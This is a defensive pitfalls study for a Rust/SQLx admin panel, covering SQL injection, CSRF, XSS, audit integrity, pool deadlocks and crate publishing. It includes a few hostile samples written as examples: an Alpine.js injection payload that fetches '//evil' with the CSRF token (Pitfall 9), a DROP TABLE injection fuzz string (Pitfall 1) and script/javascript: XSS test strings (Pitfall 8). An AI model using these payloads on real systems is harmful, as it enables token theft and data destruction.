# Pitfalls Research

**Domain:** Drop-in Admin UI for Rust web apps on SQLx (PostgreSQL), with Axum and Actix-web adapters
**Researched:** 2026-12-20
**Confidence:** HIGH for architecture and Rust/PostgreSQL failure modes; MEDIUM for exact third-party defaults (body limits, escaping details) that must be re-verified against the pinned versions.

> Scope: `sqlx-admin` is a dynamic-SQL, multi-crate, dual-framework, server-rendered admin panel.
> The pitfalls below are the ones that actually bite this shape of project, not generic web advice.
> Phase references use the SPEC phases: Phase 0 = namespace/workspace, Phase 1 = core engine + adapters + read-only browser, Phase 2 = CRUD/types/FK, Phase 3 = guardrails/audit/macro, Phase 4 = docs/release.

---

## Critical Pitfalls

### Pitfall 1: SQL injection through "validated" identifiers, ORDER BY, and filter operators

**What goes wrong:**
Table, column, sort direction, filter operator, limit/offset, and FK-lookup table names are dynamic by design. Teams validate the table name but then interpolate the *user's string* instead of the canonical name from `SchemaGraph`; they forget `dir=asc|desc`; they let `sort` reach `ORDER BY` directly; they build `WHERE {column} {operator} {value}` with an operator from the query string; or they quote with `format!("\"{}\"", input)` without doubling embedded quotes. A single `push()` with HTTP-derived text is a full-database compromise.

**Why it happens:**
`QueryBuilder::push()` is an ordinary string append with no sanitization (its own docs carry an SQL-injection warning), and identifiers *cannot* be bound as parameters in PostgreSQL. Developers mentally lump "I validated it" with "it is safe to interpolate", then miss one of the five interpolation sites. Sort direction feels harmless.

**How to avoid:**
- Model identifiers as a newtype (`Ident`) that can only be constructed from a `SchemaGraph` entry (schema + table + column), never from `&str` at the call site.
- Use enums for direction (`Asc`/`Desc`), filter operators (`Eq`, `Lt`, `IsNull`, ...), and actions. `Display` implementations emit fixed SQL.
- Quote at construction: double `"` inside the name, reject NUL/newline, always schema-qualify (`"public"."users"`).
- Clamp `per_page` (e.g. 1..=100), reject negative `LIMIT`/`OFFSET`.
- Grep-enforce: query-building modules may call `push()` only with literals or `Ident`/enum output. Add a test that fuzzes query strings with hostile names (`users"; DROP TABLE x; --`, `order`, `MixedCase`, unicode) and asserts only graph names appear in generated SQL.
- FK lookup endpoint must run the same allowlist and masking checks as the table browser.

**Warning signs:**
- Any `format!` or `push(&str)` in the same function as SQL; a `sort` or `filter` parameter named in a query builder without an enum conversion; security tests that only try `<script>` in a cell value, never in identifiers.

**Phase to address:**
Phase 1 (list/sort/search) and Phase 2 (CRUD, FK lookup). Re-verify in Phase 3 security suite.

---

### Pitfall 2: Decoding arbitrary PostgreSQL types from `PgRow`

**What goes wrong:**
`row.get::<i64, _>("id")` panics on `int4`; `try_get::<String, _>("status")` errors on a Postgres enum, `jsonb`, `uuid`, `bytea`, or a domain; `numeric` decoded as `f64` loses precision; `timestamptz` decoded as `NaiveDateTime` fails; `usize` is not a supported type at all. The panel works on the seeded demo schema and 500s on the first real customer schema. `get()` is used because `try_get()` is verbose, violating the zero-panic rule at the same time.

**Why it happens:**
`sqlx` is compile-time typed by design; a dynamic admin deliberately throws that away. Catalog metadata (`udt_name`, `data_type`) does not map 1:1 to Rust types, and every database has types nobody anticipated (domains, arrays, citext, ranges, `oid`, `money`, `inet`, `interval`, custom composites).

**How to avoid:**
- One central `decode` module returning a `CellValue` enum: `Null`, `Bool`, `Int`, `Float`, `Numeric(String)`, `Text`, `Timestamp`, `Date`, `Json(Value)`, `Uuid`, `Bytes`, `Unsupported { pg_type, text }`.
- Always decode `Option<T>` (see Pitfall 3); never call `Row::get`.
- On `ColumnDecode`, fall back to `try_get_raw` + `PgValueRef` text rendering where the format is text, and render `Unsupported` instead of erroring.
- For enums/domains/unknown user-defined types, prefer `col::text` in the SELECT (or `try_get_raw`) rather than guessing a Rust type.
- Table-driven tests per supported type with: NULL, empty string, min/max integers, `NaN`/`±Infinity` floats, high-precision numeric, timestamptz with offset, enum label containing quotes, domain over int, array, `bytea`.
- Bind direction needs the mirror image: parse form strings into the exact type the column expects, including enum casts (`$1::"my_enum"`) with an allowlisted, quoted type name.

**Warning signs:**
- `ColumnDecode` in logs; any `.get::<` in the codebase; demo-only schemas in tests; a `match udt_name` with a `_ => panic!()` arm.

**Phase to address:**
Phase 1 (read-only rows) and Phase 2 (forms and binds).

---

### Pitfall 3: NULL vs empty string vs "field not submitted"

**What goes wrong:**
Three representations collide. In rows, `try_get::<T>` on NULL is an error unless `T = Option<...>`. In HTML forms, an empty `<input>` is `""`, an unchecked checkbox sends nothing, an unselected `<select>` sends `""`, and an empty JSON textarea could mean NULL or invalid JSON. Result: editing a nullable integer with a blank field returns 400; saving a text field silently converts `NULL` to `""` (or wipes a value); an INSERT binds explicit NULL over a column default; filter `?filter[status]=` means "equal to empty" when the user meant "is null". And keyset pagination `WHERE sort_col > $1` silently drops NULL rows.

**Why it happens:**
HTTP form encoding has no NULL, and the mapping decision is usually made ad hoc in each handler instead of once in a shared form decoder.

**How to avoid:**
- Define one documented policy: for nullable non-text columns, empty input = NULL; for text columns, empty = empty string with an explicit "set NULL" control (or a tri-state select); unchecked checkbox = `false` for edit forms but "no filter" for filters.
- Represent submitted fields as `Field<T> { Missing, Null, Value(T) }`; INSERT omits `Missing` so defaults apply; UPDATE only touches `Value`/`Null`.
- Never `COALESCE` away NULL when building display or diff values.
- Pagination: use `ORDER BY col ASC NULLS LAST, pk` and a keyset predicate that handles NULL explicitly (`(col, pk) > ($1, $2)` is NULL-unsafe; branch on `$1 IS NULL`).
- Filter UI gets explicit `is null` / `is not null` operators.
- Test every supported type with NULL in the round-trip matrix.

**Warning signs:**
- A nullable column edited to blank returns 400; "N/A" shown where NULL should be; saved records where `Some("")` replaced `None`; a page of rows missing when sorting by a nullable column and paging.

**Phase to address:**
Phase 2 (forms, inserts, updates), with pagination correctness in Phase 1.

---

### Pitfall 4: Pool starvation and transaction scopes that leak or deadlock

**What goes wrong:**
A request acquires a connection and then renders templates, awaits an FK lookup, or performs another query on a *second* connection while still holding the first. With a small pool this deadlocks; with a large pool it hides until production concurrency. Variants: opening a transaction, inserting the audit row via `pool` instead of `tx` (a second connection), forgetting to commit (`commit().await` result discarded), or holding a transaction open across an introspection call. Under Actix, each worker is a thread-sharing actor, so a blocked worker stalls its whole queue.

**Why it happens:**
`PgPool` looks like a cheap handle, so every helper function acquires its own connection. Nested acquisition is invisible until the pool is exhausted.

**How to avoid:**
- Pass `&mut PgConnection` (or an executor generic) into query helpers; only the request entry point acquires.
- Mutations: one `pool.begin()` transaction, all reads/writes/audit inside it, single `commit()` whose error is mapped.
- Never hold a connection across template rendering or JSON serialization.
- Expose pool settings (`max_connections`, `acquire_timeout`, `statement_timeout`); map `PoolTimedOut` to a clear 503.
- Run the test suite with `max_connections = 1` and `= 2` in addition to defaults; run concurrent requests; assert no timeouts.
- Use `tokio::sync` primitives or `ArcSwap` for shared state; never hold a `std::sync` guard across `.await` (it fails `Send` or deadlocks).

**Warning signs:**
- Tests hang only when run in parallel; "pool timed out while waiting for an open connection"; a request that needs two connections; `Drop`-based rollback as the only error path.

**Phase to address:**
Phase 1 (read path) and Phase 2 (mutations).

---

### Pitfall 5: Lost updates and lying audit diffs (snapshot outside the write transaction)

**What goes wrong:**
The handler does `SELECT *` (autocommit), computes a diff, then `UPDATE` on another connection. Two concurrent edits interleave: the audit "before" is not the row the update actually replaced, and the second writer overwrites the first without either seeing it. Deletes capture "before" from a previous query and can log the wrong row (or none if it was already deleted).

**Why it happens:**
Read-then-write is the natural way to build a diff, and autocommit makes each statement its own transaction.

**How to avoid:**
- One transaction per mutation: `SELECT ... FOR UPDATE` (by full PK) → validate → `UPDATE ... RETURNING *` → diff → audit insert → commit.
- `DELETE ... RETURNING *` gives the before-image atomically; `INSERT ... RETURNING *` gives the after-image.
- Optionally support optimistic concurrency via a hidden `updated_at`/`xmin` check and surface "record changed since you opened it".
- Retry on SQLSTATE `40001` (serialization failure) and `40P01` (deadlock) with a bounded loop.
- Concurrency test: two tasks edit the same row; assert exactly one wins or both serialize, and audit before/after chain is consistent.

**Warning signs:**
- Audit diffs that don't match the final row; "last write wins" without any version check; audit rows whose `before_json` equals another row's `after_json` out of order.

**Phase to address:**
Phase 2 (CRUD), hardened in Phase 3 (audit).

---

### Pitfall 6: CSRF that looks right but isn't

**What goes wrong:**
Several classic near-misses: token compared with `==` (timing leak); token is a random value stored nowhere and never verified against a cookie (double-submit skipped); token not bound to the actor (a token minted for user A works for B); cookie set without `HttpOnly`/`SameSite`/`Secure`; `Path` not matching the mount prefix; header extraction works in Axum but the Actix adapter drops custom headers; CSRF enforced only on some routes; method override (`_method=DELETE`) applied *after* the CSRF check or read-only check; token accepted from a query parameter (leaks into logs/Referer). Also `HttpOnly` means JS cannot read the cookie, so the token must reach Alpine through a meta tag or hidden input.

**Why it happens:**
CSRF is "obviously fine" once a token exists, and the dual-framework adapter boundary makes it easy for one framework to forward fewer headers/cookies than the other.

**How to avoid:**
- HMAC-SHA256 over (actor/session identifier, nonce, optional expiry) with a server secret from config; verify with `hmac::Mac::verify_slice` (constant time), never `==`.
- Double-submit: same token in cookie and in meta tag/hidden field; compare them and the signature.
- Cookie: `HttpOnly; SameSite=Strict` (document the trade-off), `Secure` when the request is HTTPS, `Path={base_path}`, no `Domain` unless required.
- Enforce for every non-safe method *after* method override resolution, in the core dispatcher (not per adapter), with an explicit exception list (`GET`, `HEAD`, `OPTIONS`, asset and FK-lookup routes).
- Adapters must forward all headers and the raw `Cookie` header; parse cookies in core so Axum and Actix behave identically.
- Defense in depth: check `Origin`/`Sec-Fetch-Site` when present.
- Multi-instance deployments need a shared secret; document rotation.
- Tests: POST without token → 403 on both frameworks; token from another actor → 403; GET never mutates; DELETE via `_method` without token → 403.

**Warning signs:**
- `curl -X POST` without a token succeeds; CSRF tests exist only for Axum; cookie visible in document.cookie; token in URL; `insert(SET_COOKIE)` overwriting the session cookie.

**Phase to address:**
Phase 3 (guardrails), with header plumbing tested from Phase 1.

---

### Pitfall 7: Audit log that records something, but not the truth

**What goes wrong:**
The audit insert runs on a separate connection or after commit: a failed audit leaves an unaudited mutation, or a rolled-back mutation leaves a phantom entry. Actor is `None`/empty because the adapter forgot to copy extensions. The JSON diff is produced by `serde_json::to_value(row)` that fails on `bytea`/`numeric`/`timestamptz`, so every field logs as `null`. Masked columns are written in cleartext into `before_json`. Composite PKs are stored as a concatenated string that cannot be parsed back. Deletes have no before-image. A no-op update logs a "change". The audit table appears in the admin UI and can be edited (or audited recursively). Auto-creation races on multi-instance startup.

**Why it happens:**
Audit is treated as a logging side effect rather than part of the transaction's correctness contract, and the serialization of Postgres rows is underestimated.

**How to avoid:**
- Audit write in the same transaction; if it fails, roll back the mutation (fail closed). Make the policy explicit and tested.
- Actor comes from `AdminActor` in extensions; record a stable id and an explicit `"system"`/`"anonymous"` when absent. Test that both adapters inject it.
- Canonicalize row → JSON via the same `CellValue` decoder as the UI; mask/redact before serializing; record `changed_fields` and a redacted diff when values are sensitive.
- Store `record_pk` as JSON (array of `{column, value}` or a JSON array in PK order), not a delimiter-joined string.
- Capture insert (`after`), update (`before` + `after`), delete (`before` only); skip no-op updates or mark them.
- Use `now()` from PostgreSQL, not the app clock.
- Create the audit table once under an advisory lock or via the host app's migration; exclude it from `SchemaGraph` and from editing; index `(table_name, record_pk, created_at)`; plan retention.
- Audit viewer: escape everything, paginate, and never render `after_json` with `x-html`.
- Test: mutation count == audit count for success and failure paths; concurrent failures leave no entries.

**Warning signs:**
- Audit rows exist for failed edits; actor empty; `before_json = {"id": null, ...}`; the masked fixture string appears in the audit table; delete has only `after`; two audit tables or startup errors when running two instances.

**Phase to address:**
Phase 3, with the diff/decoder foundation from Phase 1-2.

---

### Pitfall 8: Askama auto-escaping assumptions

**What goes wrong:**
Askama picks its escaper from the template extension (or `ext`), not from where the value lands. A partial named `.txt`, an inline `source = "..."` template without `ext`, or a template included into a different context can silently lose HTML escaping. Then `|safe` is used for "I need raw HTML here", and user data flows through it. HTML escaping also does not protect JS, CSS, or URL contexts: `href="javascript:{{ user }}"`, `<script>var rows = {{ json }};</script>` (a `</script>` in data breaks out), or user input inside an HTML comment.

**Why it happens:**
Auto-escaping feels like a global property ("Askama is safe"), and `|safe` is the only way to compose rendered fragments.

**How to avoid:**
- All templates are `.html` (or explicit `ext = "html"`); add a test/lint that rejects templates with a non-escaping ext.
- Ban `|safe` except on a dedicated `TrustedHtml` newtype produced only by rendering another Askama template.
- URL attributes: allowlist schemes (`http`, `https`, `mailto`, relative `/`) or omit the link.
- Embed JSON in `<script type="application/json">` via a dedicated escaping helper (escape `<`, `>`, `&`, `'`), never raw `serde_json` inside a JS string.
- Keep user values out of `style`, `onclick`, and Alpine expression attributes entirely (see Pitfall 9).
- Add rendering tests with hostile values (`"><script>`, `</script>`, `javascript:alert(1)`) and assert the output contains no unescaped payload.

**Warning signs:**
- Any `|safe`; templates with `.txt`/no ext; interpolation inside `href`, `<script>`, comments, or `x-data`.

**Phase to address:**
Phase 1 (layout/table), Phase 2 (forms).

---

### Pitfall 9: Alpine.js expression injection and `x-html` XSS

**What goes wrong:**
`x-data="fkLookup('{{ table }}')"` is not protected by HTML escaping: the HTML parser unescapes entities before Alpine evaluates the expression, so a value containing `') ; fetch('//evil', {body: document.querySelector('meta[name=csrf-token]').content}) //` becomes executable JS in the admin origin. The same applies to `@click`, `:class`, `x-init`, `x-show`. Separately, `x-html` (or `innerHTML` in the fetch helper) renders server-provided display names or error strings as HTML.

**Why it happens:**
HTML escaping is mistaken for JavaScript-string escaping, and Alpine expressions are strings evaluated at runtime.

**How to avoid:**
- Never interpolate dynamic values into Alpine expression source. Put data in `data-*` attributes (HTML-escaped) and read it with `$el.dataset` / `dataset` inside a component, or serialize into `<script type="application/json">` and parse.
- Use `x-text` for all user-derived text; never `x-html` with data. For server-rendered fragments, fetch trusted Askama partials only.
- The fetch helper uses relative URLs built from the base-path meta tag, sends the CSRF header, checks `response.ok`, and renders errors with `textContent`.
- Pin the vendored Alpine version, ship its MIT license, and never load from a CDN.
- Decide CSP early: Alpine v3 evaluates expressions with `new Function`, so strict CSP needs `'unsafe-eval'` or the CSP build of Alpine. Document the chosen policy.
- Accessibility: combobox `role`/`aria-*`, keyboard support, focus return, `x-cloak`, `prefers-reduced-motion`.

**Warning signs:**
- Any `{{ }}` inside an `x-*` attribute; `x-html` anywhere; a table named `foo'bar` breaks the widget; CSP console errors on first load.

**Phase to address:**
Phase 1 (`dataTable`) and Phase 2 (`fkLookup`).

---

### Pitfall 10: rust-embed behaves differently in debug and release (and breaks packaging)

**What goes wrong:**
In debug builds `rust-embed` reads assets from the filesystem at runtime; in release it embeds them (the crate documents exactly this: "loads files into the rust binary at compile time during release and loads the file from the fs during dev"). Debug binaries therefore carry an absolute dev path and fail elsewhere; more importantly, assets referenced from the *workspace root* (`assets/`) are outside each crate's directory and are not included in the `.crate` package, so the published `sqlx-admin-core` fails to compile (or serves nothing) on docs.rs/consumer machines even though `cargo run` works in the repo. Tests can pass for months because they run from the workspace.

**Why it happens:**
The dev loop never exercises the packaged crate, and `#[folder = "../../assets"]` feels harmless in a workspace.

**How to avoid:**
- Keep embedded assets and Askama templates inside the crate that uses them (`crates/sqlx-admin-core/assets/`, `.../templates/`).
- Verify with `cargo package -p sqlx-admin-core --list` that every asset/template is present, then build and run the packaged crate in a temp dir.
- Consider the `debug-embed` feature for CI/tests so debug behavior matches release.
- Serve assets with correct `Content-Type` (`mime_guess`), cache headers, and no path traversal (`get()` by exact name, reject `..`).
- Include third-party licenses for vendored Alpine.

**Warning signs:**
- Works with `cargo run`, 404/panic after `cargo install` or in Docker; docs.rs build failure; `cargo package` warning about a missing path; absolute paths in debug output.

**Phase to address:**
Phase 1, re-verified in Phase 4 release packaging.

---

### Pitfall 11: Stale or incomplete SchemaGraph, and unqualified identifiers

**What goes wrong:**
The graph is built at startup only, so a migration after deploy makes the UI 404 or, worse, fall back to the raw path string. Unqualified table names resolve through `search_path` and hit the wrong schema when two schemas contain `users`. The graph lists tables the DB user cannot `SELECT` (500 on click), partition children twice, views with no PK (edit crashes), materialized views, foreign tables, dropped/generated/identity columns, and the audit table itself. Mixed-case and reserved names are lowercased somewhere in the URL layer. FK targets that reference a unique non-PK column or are composite/self-referencing are mishandled.

**Why it happens:**
`information_schema` is convenient but lossy; catalog details (`relkind`, `attidentity`, `attgenerated`, `pg_constraint`) are easy to ignore; and `search_path` is invisible in tests where only `public` exists.

**How to avoid:**
- Introspect from `pg_catalog` + `information_schema`, always schema-qualify generated SQL, and allowlist schemas explicitly.
- Filter by `has_table_privilege(current_user, oid, 'SELECT')`; classify `relkind` (`r`, `p`, `v`, `m`, `f`) and mark non-editable relations read-only in the UI.
- Exclude audit and migration tables by default; preserve case exactly; URL-encode/decode once through a shared helper.
- Detect no-PK tables and disable edit/delete with a visible notice.
- Handle composite/self/cross-schema FKs; resolve enum labels and domains from `pg_type`.
- Make the graph replaceable atomically (`ArcSwap`) and expose a CSRF-protected refresh; keep an `Arc` snapshot per request.
- Test against a deliberately gnarly schema: mixed-case names, reserved words, a view, a partitioned table, a no-PK table, two schemas with the same table name, a composite FK, an enum with quotes in labels.

**Warning signs:**
- Clicking a listed table 500s; the same table appears twice; a renamed table still appears; `users` shows the wrong rows with a non-default `search_path`; edit link for a view.

**Phase to address:**
Phase 1 (introspection), extended in Phase 2 (PK/FK).

---

### Pitfall 12: Feature unification surprises (umbrella defaults, both adapters, SQLx TLS)

**What goes wrong:**
Cargo unifies features across the workspace and dependency graph. `cargo test --all-features` enables `axum` *and* `actix` at once, so code must compile in that combination, not just each alone. An umbrella default feature that enables `axum` forces every Actix user to compile hyper/tower. Naming a feature the same as an optional dependency creates an implicit feature and `dep:` semantics get muddled. Enabling both `sqlx` TLS features (`tls-rustls` and `tls-native-tls`) is a hard compile error, which a downstream user can trigger by enabling their own SQLx features. Dev-dependencies in the workspace can also silently turn on extra features for tests.

**Why it happens:**
Features are additive and global; each crate's `Cargo.toml` looks fine in isolation.

**How to avoid:**
- Umbrella defaults: only `audit-log` and `macros` (per SPEC). `axum`/`actix` are opt-in.
- Use `dep:` syntax and keep core free of framework dependencies (including dev-dependencies; put dual-framework tests in the umbrella or examples).
- Pin exactly one SQLx runtime/TLS combination in core and document how consumers should not add another.
- Maintain a CI matrix: core no-default, core all, axum only, actix only, both, umbrella default, umbrella no-default. `cargo tree -e features` to inspect.
- `cargo hack --each-feature` for spot checks.

**Warning signs:**
- Actix-only build compiles axum; `--all-features` fails with a TLS conflict; an example enables a feature nobody asked for; `cargo tree -e features` shows two runtimes.

**Phase to address:**
Phase 0 (workspace layout) and Phase 1.

---

### Pitfall 13: MSRV drift and toolchain-dependent lint failures

**What goes wrong:**
`rust-version` is declared but never checked, and a `cargo update` pulls a transitive crate whose MSRV exceeds 1.94. Or CI passes on stable, but `cargo +1.94 check` fails on edition-2024 syntax or a dependency's new API. Conversely, clippy on a fresh stable raises new lints and `-D warnings` turns them into build failures unrelated to the change. docs.rs builds on its own toolchain, which may not be the MSRV.

**Why it happens:**
MSRV is a promise, not a property of the dependency graph; semver-compatible releases may still raise MSRV (a known ecosystem ambiguity).

**How to avoid:**
- `rust-version` in `[workspace.package]`, inherited by every crate; `rust-toolchain.toml` for the dev default.
- Commit `Cargo.lock`; CI runs both stable and 1.94 jobs with `--all-features`.
- Resolver v3 (edition 2024) is MSRV-aware; keep it and treat lockfile changes as reviewable.
- Pin the clippy toolchain in CI or fix lints promptly; never bypass with `#[allow]` blanket.
- Re-check MSRV before every release (`cargo +1.94 check --workspace --all-features`).

**Warning signs:**
- `rust-version` only in the root manifest but not published crates; CI has no MSRV job; a dependency bump PR changes the lockfile without an MSRV note.

**Phase to address:**
Phase 0, enforced every phase.

---

### Pitfall 14: crates.io publish ordering and irreversible publishes

**What goes wrong:**
Publishing the umbrella before core/adapters fails; `cargo publish --dry-run` for a dependent crate fails until its dependency exists in the registry index, so "dry-run then publish" cannot be done naively in order. The index takes time to update, so an immediate next publish may still fail. Every publish is permanent: versions cannot be overwritten, code cannot be deleted, and `cargo yank` only stops new lockfiles from selecting a version. A broken `0.0.1` placeholder is permanent; a bad `0.1.0` can only be yanked and superseded by `0.1.1`. A dirty git tree blocks publish, and a `.crate` over the 10 MB limit (demo GIFs, assets) is rejected after the version is burned in your head.

**Why it happens:**
The dependency chain is five crates deep and the registry is eventually consistent; the permanence is easy to underestimate.

**How to avoid:**
- Publish order: `sqlx-admin-core` → `sqlx-admin-macros` → `sqlx-admin-axum` / `sqlx-admin-actix` → `sqlx-admin`. Wait/retry until each is visible (`cargo search`, index check) before the next.
- Give path dependencies a `version`; keep all five versions in lockstep via `[workspace.package]`.
- `cargo package --list` + `cargo publish --dry-run` for core; for dependents, accept that the final check happens after the dependency is live, or use a tool (`cargo-release`, `release-plz`).
- Commit, tag, and publish from a clean tree; keep the token in CI secrets/trusted publishing.
- Check `docs.rs` build status after each publish.
- Treat placeholder `0.0.1` crates as real releases: valid metadata, README, license, and docs.rs config, because they are permanent too.
- If something is wrong: yank, fix, bump patch. Never attempt to "fix" a published version.

**Warning signs:**
- A release checklist that says "publish all"; no version bump policy; `--allow-dirty` in history; a path dependency without `version`; assets in `.crate` approaching the limit.

**Phase to address:**
Phase 0 (reserve names) and Phase 4 (release).

---

### Pitfall 15: docs.rs metadata and cross-crate documentation

**What goes wrong:**
docs.rs builds with default features unless configured, so the adapter docs show nothing or fail on feature-gated items; cross-crate intra-doc links break because `sqlx-admin-core` is not yet published at the version the adapter references; `--cfg docsrs` is used without gating attributes; doc examples require a PostgreSQL connection and fail `cargo test --doc` in CI (docs.rs itself does not run doctests); broken links only warn locally but are buried in a huge build log.

**Why it happens:**
Docs are treated as an afterthought after code compiles, and docs.rs configuration lives in manifest metadata that nobody reads locally.

**How to avoid:**
- `[package.metadata.docs.rs]`: `all-features = true` for the umbrella; explicit `features` for adapter crates; `rustdoc-args = ["--cfg", "docsrs"]` where `doc_cfg` attributes are used.
- `#![cfg_attr(docsrs, feature(doc_cfg))]` in crates that annotate feature-gated APIs (docs.rs supports nightly-only doc attributes when configured; verify on the first build).
- Doctests that need a DB or a server are `no_run` (still compiled) or `ignore` sparingly; `cargo test --doc` runs in CI.
- Run `RUSTDOCFLAGS="-D warnings" cargo doc --workspace --all-features --no-deps` in CI.
- Publish in dependency order so docs.rs can resolve links.
- Include `readme`, `repository`, `license`, `keywords`, `categories` in every crate.

**Warning signs:**
- docs.rs shows an empty adapter page; "broken intra-doc link" warnings only under `--all-features`; doctests in the DB test job; missing docs badges.

**Phase to address:**
Phase 4, configured early in Phase 0 so placeholders are correct.

---

### Pitfall 16: Compile times and the dual-framework test matrix

**What goes wrong:**
A cold build of SQLx + rustls + Askama + Axum + Actix takes minutes; every template edit re-runs the Askama proc macro for the whole crate; `cargo test --all-features` builds both adapters, both examples, and doctests. Developers stop running the full matrix, and the "dual-framework verification" rule quietly becomes "Axum only". CI exceeds sensible timeouts or caches nothing.

**Why it happens:**
The project is deliberately broad (5 crates, 2 frameworks, Postgres, templates), and features are unified in one build.

**How to avoid:**
- Inner loop: `cargo check -p sqlx-admin-core`; test one adapter at a time (`-p sqlx-admin-axum`).
- CI: split jobs (fmt, clippy, core tests, axum E2E, actix E2E, docs, MSRV), use `Swatinem/rust-cache`/sccache, `lld`/`mold`, `cargo nextest`.
- Keep `sqlx-admin-core` framework-free (also reduces feature unification).
- Feature-gate examples so each builds only its adapter.
- Doctests in a separate job; avoid a full workspace build before every test.
- Profile dev/test builds if link time dominates (`split-debuginfo`, lower debug info).

**Warning signs:**
- CI over ~20 minutes; local `cargo test` avoided; only one adapter's tests run in PRs; rebuild after a template tweak is tens of seconds.

**Phase to address:**
Phase 0 (workspace/CI) and continuously.

---

### Pitfall 17: Axum vs Actix behavioral divergence (body limits, extractors, base path, cookies, errors)

**What goes wrong:**
The same admin form succeeds on Axum and gets 413 on Actix (or vice versa): Axum's `Bytes`/`Json`/`Form`/`String` default to a 2 MB body limit; Actix's `JsonConfig` defaults to 2 MB but `FormConfig`/`PayloadConfig` are much smaller (commonly 256 KiB). Extractor rules differ: Axum requires the single body-consuming extractor to be the *last* handler argument and it must implement `FromRequest`; Actix extracts in handler order and a body extractor consumes the payload, with `HttpRequest` conventionally first. Base path differs: Axum `nest` strips the prefix (and `OriginalUri` reconstructs it), while Actix scope matching and `req.path()` behave differently around trailing slashes. Cookies: Axum has no cookie extractor in the box; Actix has `HttpRequest::cookie`. `HeaderMap::insert(SET_COOKIE, ...)` replaces all prior cookies instead of appending. Rejection bodies/status codes differ (Axum's `JsonRejection` vs Actix's `JsonPayloadError`), so "identical adapters" drift.

**Why it happens:**
Each framework's defaults are sensible in isolation; the admin panel is the first place where both must produce byte-identical behavior.

**How to avoid:**
- The core abstraction should own the whole body: adapters extract `http::Request`/`HttpRequest` + `Bytes` and hand everything to `AdminPanel::handle`. Then extractor ordering stops mattering.
- Set explicit body limits in both adapters from one shared config; test payloads just under and over the limit on both.
- Parse cookies and headers in core from raw values; never rely on framework cookie helpers for behavior.
- For multiple `Set-Cookie`, use `HeaderMap::append` (Axum) and `HttpResponse` cookie builders (Actix); test two cookies.
- Canonicalize the base path in one adapter-level function; test mounts at `/admin`, `/internal/db`, and with a trailing slash.
- E2E suite runs the same HTTP assertions against real servers on ephemeral ports (one client library), not two different test harnesses.
- Normalize errors in the core: the adapter only maps `AdminError` → response; assert identical status and body across frameworks for malformed input, 403, 404, 413, 500.

**Warning signs:**
- A test marked `#[cfg(feature = "axum")]` for behavior; different JSON error shapes; 413 only observed with large JSONB; delete works via one framework; trailing-slash 404 on one mount.

**Phase to address:**
Phase 1 (adapters), enforced by the shared E2E suite in every later phase.

---

### Pitfall 18: Composite primary keys and path encoding

**What goes wrong:**
PK tuples are joined with `-` or `,`, so a text component containing the delimiter splits wrong; values are percent-encoded when generating links and decoded again by the framework (double decode); a PK containing `/`, `%`, `+`, or empty string breaks routing; PK column order from `conkey` is not stable across code paths (URL vs `WHERE` vs audit); UUID case and numeric formatting (`01` vs `1`) differ between link generation and binding.

**Why it happens:**
Single-column integer PKs dominate examples, and tuple encoding gets invented ad hoc when composite support lands.

**How to avoid:**
- One canonical codec used for both encode and decode: e.g. base64url of a JSON array of typed values, or length-prefixed components. Never a raw delimiter.
- Preserve the catalog's PK column order everywhere; store it once in the `SchemaGraph`.
- Validate arity and decode each component to the column's type before binding; reject unknown extra components.
- Generate `WHERE` from the same list: `("a", "b") = ($1, $2)` or `a = $1 AND b = $2` consistently.
- Audit `record_pk` uses the same encoder.
- Property test: for random component values (including delimiters/unicode/empty), encode → URL → decode → equal.

**Warning signs:**
- Works for one PK, edit link is empty for another; `400` on keys containing `+`; audit PK not resolvable back to a row.

**Phase to address:**
Phase 2.

---

### Pitfall 19: Matching PostgreSQL errors by message text instead of SQLSTATE

**What goes wrong:**
`if err.to_string().contains("duplicate key")` gives friendly errors on the developer's machine but breaks with a different locale/server version, and the fallback dumps the raw database error into HTML (leaking table, column, and sometimes values). Foreign-key and not-null violations get the same generic 500.

**Why it happens:**
The message is right there in the error string; SQLSTATE requires knowing `sqlx::Error::Database` and downcasting.

**How to avoid:**
- Match `sqlx::Error::Database(db)` → `db.code()`: `23505` unique, `23503` FK, `23502` not-null, `23514` check, `22P02` invalid input, `22003` out of range, `40001`/`40P01` retry, `42501` permission, `42P01` undefined table.
- Use `db.constraint()`, `db.table()`, `db.column()` (via `PgDatabaseError` downcast) to highlight the right form field by consulting the `SchemaGraph`.
- Unknown codes: log details with tracing, return a generic 500 with a request id; never echo the DB message.
- Tests per SQLSTATE with a fixture schema.

**Warning signs:**
- String matching in the error mapper; raw SQL in a response; only one constraint type tested.

**Phase to address:**
Phase 2.

---

### Pitfall 20: Masked/denied columns leaking through side channels

**What goes wrong:**
Masking is implemented in the table template only. The secret still leaks through: the edit form's `value`, the detail page, search (`q` matches the masked column), filters and sort (an oracle on the value), FK display labels and the FK lookup JSON, the audit log's `before_json`/`after_json`, unique-violation error messages that include the offending value, pagination counts, and future export endpoints. Worse, a masked column used as a PK or FK target breaks links.

**Why it happens:**
Masking is treated as a rendering concern instead of an access policy, and templates are the easiest place to apply it.

**How to avoid:**
- A `ColumnPolicy` applied at the lowest data layer: row decoder, serializer, audit redactor, filter/sort/search allowlist. Templates never see the raw value.
- Deny filter/sort/search on masked columns unless explicitly enabled with a documented risk.
- Audit diff stores `{ "password_hash": { "changed": true } }`, not the values.
- Disallow masking PK/FK-target columns, or document the consequences.
- Test: put a unique sentinel in every masked column, hit every route (list, detail, edit, FK lookup, audit viewer, error paths), assert the sentinel never appears, and assert the audit table does not contain it.

**Warning signs:**
- Sentinel greppable in responses; masked value visible in view-source; audit diff contains it; sorting by the masked column changes order.

**Phase to address:**
Phase 3 (guardrails), with the policy hook designed in Phase 1.

---

### Pitfall 21: Prepared-statement cache churn from dynamic SQL

**What goes wrong:**
Every distinct filter/sort/column combination produces a distinct SQL string. SQLx prepares and caches statements per connection; a fuzzer or a busy admin session can create unbounded cache growth and memory pressure, and one-off statements waste preparation time. SQLx's own `QueryBuilder` docs recommend `.persistent(false)` when the tuple shape varies.

**Why it happens:**
Dynamic SQL is inherently non-repeating, but the default query path assumes reuse.

**How to avoid:**
- Call `.persistent(false)` on dynamically shaped list/edit queries; keep static queries cached.
- Bound the combinatorial space (fixed filter set, fixed sort allowlist) where possible.
- Monitor `pg_prepared_statements` and the pool's statement cache capacity in tests.
- Measure before normalizing SQL into a fixed-bind shape; constant-folded conditions can ruin plans.

**Warning signs:**
- Statement count per connection grows without bound during a fuzz test; memory grows after many pages with different filters.

**Phase to address:**
Phase 1, re-measured in Phase 2.

---

## Technical Debt Patterns

| Shortcut | Immediate Benefit | Long-term Cost | When Acceptable |
|----------|-------------------|----------------|-----------------|
